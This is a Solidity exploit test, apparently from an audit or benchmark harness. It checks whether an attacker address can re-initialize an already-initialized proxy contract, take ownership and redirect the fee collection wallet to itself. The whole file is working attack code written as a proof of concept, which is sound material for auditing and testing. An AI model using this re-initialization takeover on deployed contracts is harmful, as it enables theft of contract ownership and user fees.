// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xBEEF);

        // Proxy was already initialized in setUp() with reinitializer(5).
        // Attempt to re-initialize as an arbitrary attacker.
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "re-initialize did not succeed");

        // If re-init succeeded, attacker would own the contract and could set fee wallet.
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "attacker did not gain ownership");
    }
}
